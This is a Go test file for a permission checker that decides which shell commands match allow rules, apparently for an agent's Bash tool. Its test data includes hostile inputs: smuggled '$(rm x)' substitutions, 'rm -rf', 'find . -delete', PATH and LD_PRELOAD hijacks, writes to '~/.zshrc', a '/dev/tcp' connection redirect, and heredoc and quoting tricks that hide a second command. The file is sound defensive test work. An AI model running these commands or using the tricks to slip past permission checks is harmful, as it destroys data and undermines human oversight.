package permission

import (
	"slices"
	"strings"
	"testing"
)

type allowCase struct {
	rule    string
	allowed []string
	asked   []string
}

func checkAllowed(t *testing.T, cases []allowCase) {
	t.Helper()
	for _, c := range cases {
		for _, command := range append(slices.Clone(c.allowed), c.asked...) {
			want := slices.Contains(c.allowed, command)
			missing, allowed := AllowedCommand([]string{"WebFetch", "Bash(unrelated)", c.rule}, command, Dirs{}, nil)
			if allowed != want || allowed != (len(missing) == 0) {
				t.Errorf("%s on %q: allowed %v, missing %q, want %v", c.rule, command, allowed, missing, want)
			}
		}
	}
}

func TestAllowRulesFollowTheDocumentedWildcards(t *testing.T) {
	checkAllowed(t, []allowCase{
		{"Bash(npm run build)", []string{"npm run build", "npm  run 'build'"}, []string{"npm run build --watch"}},
		{"Bash(npm run *)", []string{"npm run build", "npm run test --watch", "npm run"}, []string{"npm install"}},
		{"Bash(git log * main)", []string{"git log --oneline main"}, []string{"git log main", "git push origin main"}},
		{"Bash(* --version)", []string{"node --version"}, []string{"node -v"}},
		{"Bash(ls *)", []string{"ls -la", "ls"}, []string{"lsof"}},
		{"Bash(ls:*)", []string{"ls -la", "ls"}, []string{"lsof"}},
		{"Bash(ls*)", []string{"ls -la", "lsof"}, nil},
		{"Bash(* --help *)", []string{"npm --help x"}, []string{"npm --help"}},
		{"Bash(git:* push)", nil, []string{"git push"}},
		{"Bash(git commit -m \"wip *\")", []string{"git commit -m 'wip x'"}, []string{"git commit -m x"}},
		{"*", nil, []string{"ls"}},
		{"B*", nil, []string{"ls"}},
		{"Bash()", nil, []string{"ls"}},
		{"Bash(ls", nil, []string{"ls"}},
	})
}

func TestABareBashRuleAllowsWhatTheParserReads(t *testing.T) {
	for _, rule := range []string{"Bash", "Bash(*)"} {
		checkAllowed(t, []allowCase{{rule, []string{
			"ls", "PATH=. npm test", "npm test && rm -rf x", "find . -delete", "watch ls", "echo $((x)) ${!y}", "let x=1", "coproc ls",
		}, []string{"npm test &&", "echo 'x", "op=+; echo $((1 $op 2))", "", "# note", "ls > out"}}})
	}
}

func TestEveryPartOfACommandMustBeAllowed(t *testing.T) {
	checkAllowed(t, []allowCase{{"Bash(npm *)", []string{
		"npm test && npm run x", "npm a; npm b | npm c & npm d\nnpm e", "(npm test)", "{ npm test; }", "! npm test", "npm test $(npm bin)",
		"if npm a; then npm b; else npm c; fi", "for f in a b; do npm run $f; done", "while npm a; do npm b; done",
		"case x in x) npm test;; esac", "f() { npm test; }; npm x", "[[ -f x ]] && npm test", "npm test # rm x", "npm run 'a; rm x'",
		"npm test <<EOF\nrm x\nEOF", "npm test $((1 + 2))", "npm test ${X:-y} ${a[@]} ${X:0:3}",
	}, []string{
		"npm test && rm -rf x", "npm test || rm x", "npm test; rm x", "npm test | rm x", "npm test |& rm x", "npm test & rm x", "npm test\nrm x",
		"npm test $(rm x)", "npm test \"`rm x`\"", "npm test <(rm x)", "npm test ${X:-$(rm x)}", "npm test $((1 + $(rm x)))",
		"npm test <<EOF\n$(rm x)\nEOF", "(npm test; rm x)", "{ rm x; }", "if npm a; then rm x; fi", "for f in $(rm x); do npm a; done",
		"while rm x; do npm a; done", "case x in x) rm x;; esac", "npm() { rm x; }; npm test", "[[ -n $(rm x) ]] && npm test", "coproc npm test",
		"npm test > $(rm x)", "/tmp/npm test", "./npm test", "sh -c 'npm test'", "'npm test' x", "eval npm test", "exec npm test",
	}}})
}

func TestWhatCannotBeReadIsNotAllowed(t *testing.T) {
	long := "npm " + strings.Repeat("é", maxCommand-4)
	checkAllowed(t, []allowCase{{"Bash(npm *)", []string{long}, []string{
		long + "x", "npm test &&", "npm test ||", "npm test\nfi", "npm 'test", "npm $((1 $op 2))", "", " ", "# npm test", "[[ -f x ]]", "((1))", ">/dev/null",
	}}})
}

func TestAllowRulesLookThroughTheDocumentedWrappers(t *testing.T) {
	checkAllowed(t, []allowCase{
		{"Bash(npm test *)", []string{
			"timeout 5 npm test", "timeout -k 1 --signal=KILL 5s npm test x", "time npm test", "time -p npm test", "nice npm test", "nice -n 5 npm test",
			"nohup npm test", "stdbuf -oL -e 0 npm test", "command npm test", "command -p npm test", "builtin npm test", "noglob npm test",
			"nohup nice timeout 5 npm test", "npm test", "xargs npm test", "NODE_ENV=test timeout 5 npm test",
		}, []string{
			"xargs -n1 npm test", "xargs -- npm test", "xargs", "env npm test", "env A=1 npm test", "/usr/bin/timeout 5 npm test", "nohup /tmp/npm test",
			"command -v npm test", "nocorrect npm test", "npx npm test", "sudo npm test", "watch npm test", "command time -o out npm test",
			"for x in '5 rm'; do timeout $x npm test; done", "nice -n {5,rm} npm test", "nohup NODE_ENV=x npm test", "timeout", "xargs timeout 5",
		}},
		{"Bash(npm test)", []string{"nohup npm test"}, []string{"xargs npm test"}},
		{"Bash(timeout 5 npm *)", []string{"timeout 5 npm test"}, []string{"npm test"}},
		{"Bash(time *)", []string{"time npm test"}, []string{"npm test", "time"}},
	})
}

// Bash runs a command held in the value of some variables, so no rule but one for every command allows these.
func TestBuiltinsThatSetVariablesAreAlwaysAsked(t *testing.T) {
	for _, name := range []string{"declare", "typeset", "local", "readonly", "export", "read", "let", "getopts", "mapfile", "readarray"} {
		checkAllowed(t, []allowCase{
			{"Bash", []string{name + " A=b"}, nil},
			{"Bash(" + name + " *)", nil, []string{name + " A", name + " A=b", name + " OPTIND=v", "command " + name + " A=b", "builtin " + name + " A", "time " + name + " A=b",
				"nohup time " + name + " A", "\\" + name + " A", "'" + name + "' A", name[:2] + "''" + name[2:] + " A", "A=b " + name + " A", "xargs " + name}},
			{"Bash(" + name + " A=b)", nil, []string{name + " A=b"}},
			{"Bash(* --help)", []string{"npm --help"}, []string{name + " OPTIND=v --help", "x=" + name + "; $x OPTIND=v --help"}},
		})
	}
}

func TestAllowRulesLookPastSafeVariablesOnly(t *testing.T) {
	checkAllowed(t, []allowCase{
		{"Bash(npm test *)", []string{"NODE_ENV=test npm test", "NODE_ENV='a b' LANG=C npm test"}, []string{
			"PATH=. npm test", "IFS=x npm test", "FOO=bar npm test", "NODE_ENV=x FOO=bar npm test", "NODE_OPTIONS=--require=./x npm test",
			"LD_PRELOAD=x npm test", "NODE_ENV=$(rm x) npm test", "'NODE_ENV=./x' npm test", "NODE_ENV[x]=1 npm test", "NODE_ENV=test", "PATH=.; npm test",
		}},
		{"Bash(FOO=bar *)", []string{"FOO=bar npm test", "NODE_ENV=x FOO=bar npm test"}, []string{"FOO=baz npm test", "'FOO=bar' npm test", "FOO=bar PATH=. x"}},
		{"Bash(PATH=. npm test)", nil, []string{"PATH=. npm test"}},
		{"Bash(* test)", []string{"FOO=bar npm test"}, []string{"PATH=. npm test", "PATH+=:. npm test", "LD_PRELOAD=x npm test"}},
		{"Bash(unset *)", []string{"unset A"}, []string{"unset PATH", "unset -v PATH", "unset 'a[$(rm x)]'"}},
		{"Bash(printf *)", []string{"printf %s x", "printf '%s' \"$x\""}, []string{"printf -v PATH .", "printf -vPATH .", "printf {-v,PATH,.}", "printf $x PATH .", "printf {-v,PATH,.} '$stdin'"}},
		{"Bash(test *)", []string{"test -n x"}, []string{"test $op 'a[$(rm x)]'"}},
		{"Bash(hash *)", nil, []string{"hash -p ./x npm"}},
	})
}

func TestShellTextThatHidesAnEffectIsNotAllowed(t *testing.T) {
	checkAllowed(t, []allowCase{{"Bash(npm *)", []string{"for i in a; do npm $i; done", "[[ 1 -eq 2 ]] || npm x"}, []string{
		"for PATH in .; do npm test; done", "for HOME in ./x; do npm test; done", "((PATH=1)); npm test", "npm $((PATH=1))", "let PATH=1; npm test",
		"npm ${PATH:=.}", "npm ${X=y}", "npm test {PATH}>/dev/null", "for ((PATH=1;;)); do npm test; done",
		// Bash runs the substitution inside the value of y.
		"for y in 'a[$(rm x)]'; do npm $((y)); done", "for y in 'a[$(rm x)]'; do npm ${!y}; done", "for y in '$(rm x)'; do npm ${y@P}; done",
		"for y in 'a[$(rm x)]'; do npm ${a[y]} ${a:y}; done", "for y in 'a[$(rm x)]'; do [[ $y -eq 1 ]]; npm x; done", "[[ -v 'a[$(rm x)]' ]]; npm x",
	}}})
}

// Bash, 3.2 above all, runs text here that the parser reads as quoted or as part of something else.
func TestTextTheParserMayMisreadIsNotAllowed(t *testing.T) {
	checkAllowed(t, []allowCase{{"Bash(npm *)", []string{
		"npm x \"${y:-z}\" 'it is $(rm x)'", "npm x \\\n  --y", "npm x \"$(npm <<'EOF'\nfeat(x): do it\nEOF\n)\"", "npm <<'EOF'\nit's\nEOF", "npm @(a|b)",
	}, []string{
		"npm \"${x:-'$(rm x)'}\"", "npm \"${HOME//a/'`rm x`'}\"", "npm <<EOF\n${x:-'$(rm x)'}\nEOF", "npm \"$\\\n(rm x)\"",
		"npm <<EO\nE\\\nO\nrm x\nEO\n", "npm <<EO\n\\\nEO\nrm x\nEO\n", "npm <<$'E\\x4f'\nEO\nrm x\nE\\x4f\n",
		"npm \"$(npm <<E\nE)\nrm x\nE\n)\"", "npm \"$(npm <<'E'\n)\"; rm x; npm \"$(\nE\n)\"", "npm \"$(npm <<'E'\n'\nE\n)\" ' ) \" ; rm x #'",
		"npm \"$(npm a # '\n)\" ' ) \"; rm x #'", "npm \"$(case x in x) npm '\"; rm x; npm \"' ;; esac)\"", "npm `npm '`; rm x; npm `'`",
		"npm \"$(npm <<E)\"\nrm x\n", "npm <<E; npm <<'E'\\;\nrm x\n",
		"npm hi\r#; rm x", "npm \"$$('\" ')\"; rm x #'", "npm \"$${'\" '}\"; rm x #'", "npm \"$$('\" ')\"; cd x #'\nnpm b", "npm <<E\n${x:-\nE\nrm x\n}\n", "npm <<E\n$(npm \"\nE\nrm x\nnpm \")\nE\n", "npm \"$(npm ${x#)} '\"; rm x; npm \"')\"",
		"npm \"$(npm \")\" '\"; rm x; npm \"')\"", "npm @($(rm x))", "npm /*(e:'rm x':)",
	}}})
}

func TestPrefixRulesDoNotAllowExecWrappersOrFindActions(t *testing.T) {
	checkAllowed(t, []allowCase{
		{"Bash(find *)", []string{"find . -name '*.go'", "find \"src dir\" -type f"}, []string{
			"find . -exec rm {} ;", "find . -execdir rm {} +", "find . -ok rm {} ;", "find . -delete", "find . -fprint x", "find . -fls x", "find . -files0-from x",
			"find . '-delete'", "nohup find . -delete", "xargs find .", "for a in -delete; do find . $a; done", "find . \"$a\"", "find . -{delete,x}", "find . *",
			"find . $'-d\\x65lete'",
		}},
		{"Bash(find build -type f -delete)", []string{"find build -type f -delete"}, []string{"find . -type f -delete"}},
		{"Bash(find . -name *)", nil, []string{"find . -name '*.tmp' -delete"}},
		{"Bash(/usr/bin/find *)", []string{"/usr/bin/find ."}, []string{"/usr/bin/find . -delete"}},
		{"Bash(nohup *)", []string{"nohup ls"}, []string{"nohup find . -delete", "nohup watch ls"}},
		{"Bash(watch *)", nil, []string{"watch ls"}},
		{"Bash(setsid *)", nil, []string{"setsid ls"}},
		{"Bash(ionice *)", nil, []string{"ionice ls"}},
		{"Bash(flock *)", nil, []string{"flock x ls"}},
		{"Bash(watch ls)", []string{"watch ls"}, nil},
	})
}

func TestARedirectToAFileIsNotAllowed(t *testing.T) {
	checkAllowed(t, []allowCase{{"Bash(npm *)", []string{
		"npm test > /dev/null", "npm test >/dev/null 2>&1", "npm test &>/dev/null", "npm test </dev/null", "npm test 2>&-", "npm test <&3", "npm test <<<x",
	}, []string{
		"npm test > ~/.zshrc", "npm test >> x", "npm test 2> x", "npm test &> x", "npm test &>> x", "npm test >| x", "npm test <> x", "npm test < x",
		"npm test >& x", "npm test > /dev/null/../x", "(npm test) > x", "> x",
	}}})
}

func TestARedirectNeedsARuleForItsFile(t *testing.T) {
	d := project(t)
	rules := []string{"Bash(npm *)", "Bash(cd *)", "Edit(out/**)", "Edit(//dev/**)", "Edit(keys/**)", "Read(in/**)", "Edit(~/logs/**)"}
	for command, want := range map[string]string{
		"npm test > out/log": "", "npm test >> 'out/a b' 2>&1": "", "npm test &> ./out/log": "", "npm test >| out/log": "", "npm test < in/x > out/log": "",
		"cd sub; npm test > " + d.Cwd + "/out/log": "", "npm test > " + d.Home + "/logs/x": "",
		"npm test > in/x": "> in/x", "npm test < out/x": "< out/x", "npm test <> out/x": "<> out/x", "npm test > out/../in/x": "> out/../in/x",
		// What the shell makes of these is not known here, or leaves the directory the rule starts from.
		"npm test > ~/logs/x": "> ~/logs/x", "npm test > out/*": "> out/*", "npm test > out/$x": "> out/$x", "npm test > \"out/$x\"": "> out/$x", "npm test > out/{a,b}": "> out/{a,b}",
		"cd sub; npm test > out/log": "> out/log", "npm test > out/log; command cd sub": "> out/log",
		"npm test > out/log; eval 'cd sub'": "> out/log", "npm test > out/log; . ./go.sh": "> out/log", "npm test > out/log; source ./go.sh": "> out/log",
		"npm test > out/log; trap 'cd sub' DEBUG": "> out/log", "npm test > out/log; {cd,sub}": "> out/log", "npm test > out/log; $'c\\x64' sub": "> out/log",
		"npm test > out/log; a=c; ${a}d sub": "> out/log", "f() { npm test; }; npm test > out/log": "> out/log", "npm test > out/log; mapfile -C 'cd sub' x": "> out/log",
		"npm test > out/log; jobs -x cd sub": "> out/log", "npm test > out/log; shopt -s expand_aliases": "> out/log", "npm test > out/log; set -o posix": "> out/log",
		"npm test > out/log; BASH_ALIASES[z]='cd sub'": "> out/log", "npm test > out/log; exec npm": "> out/log",
		"echo a; printf b; test -f x; pwd; npm test > out/log": "",
		// Bash opens a connection.
		"npm test > /dev/tcp/example.com/80": "> /dev/tcp/example.com/80",
		"npm test > keys/id":                 "> keys/id",
	} {
		missing, allowed := AllowedCommand(rules, command, d, nil)
		if strings.Contains(command, "log; ") || strings.HasPrefix(command, "f()") || strings.HasPrefix(command, "echo a") {
			missing, allowed = AllowedCommand([]string{"Bash", "Edit(out/**)"}, command, d, nil)
			missing = slices.DeleteFunc(missing, func(part string) bool { return part != want })
		}
		if allowed != (want == "") || strings.Join(missing, ";") != want {
			t.Errorf("%q: allowed %v, missing %q, want %q", command, allowed, missing, want)
		}
	}
	if missing, allowed := AllowedCommand([]string{"Bash", "Edit"}, "npm test > /anywhere/x", d, nil); !allowed {
		t.Errorf("a bare Edit rule: missing %q", missing)
	}
}

// A rule for every command already grants sh -c, cp and tee, which write anywhere, so what the parser misreads is not
// looked for under it.
func TestARuleForEveryCommandDoesNotLookForHiddenOnes(t *testing.T) {
	rules := []string{"Bash", "Edit(out/**)"}
	for command, want := range map[string]bool{
		"cat <<E\n\\\nE\ncd sub\nE\nnpm > out/log": true, "sh -c 'cd sub; npm > out/log'": true, "cd sub; npm | tee out/log": true, "cd sub; npm > out/log": false,
	} {
		if missing, allowed := AllowedCommand(rules, command, project(t), nil); allowed != want {
			t.Errorf("%q: allowed %v, missing %q, want %v", command, allowed, missing, want)
		}
	}
}

func TestTheMissingPartsAreNamed(t *testing.T) {
	for command, want := range map[string][]string{
		"npm test && rm -rf 'a b'; rm -rf 'a b' | ls": {"rm -rf 'a b'"},
		"FOO=1 foo $(rm x) > ~/.zshrc":                {"FOO=1 foo $(rm x)", "rm x", "> ~/.zshrc"},
		"for PATH in .; do npm x $((y)); done":        {"for PATH in .", "$((y))"},
		"npm test &&":                                 {"npm test &&"},
		"((1))":                                       {"((1))"},
	} {
		missing, allowed := AllowedCommand([]string{"Bash(npm *)", "Bash(ls)"}, command, Dirs{}, nil)
		if allowed || !slices.Equal(missing, want) {
			t.Errorf("%q: allowed %v, missing %q, want %q", command, allowed, missing, want)
		}
	}
}

func TestReadOnlyCommandsNeedNoRule(t *testing.T) {
	readOnly := func(words []string) bool { return slices.Contains([]string{"ls", "find", "export"}, words[0]) }
	for command, want := range map[string]bool{
		"ls -a": true, "npm test && ls": true, "NODE_ENV=x timeout 5 ls": true, "find . -type f": true,
		"rm x": false, "ls $(rm x)": false, "ls > x": false, "FOO=x ls": false, "PATH=. ls": false, "/tmp/ls": false,
		// The files xargs adds are unknown.
		"npm test | xargs ls": false, "find . -delete": false, "export PATH=.": false, "NODE_ENV=x": false,
	} {
		if missing, allowed := AllowedCommand([]string{"Bash(npm *)"}, command, Dirs{}, readOnly); allowed != want {
			t.Errorf("%q: allowed %v, missing %q, want %v", command, allowed, missing, want)
		}
	}
}
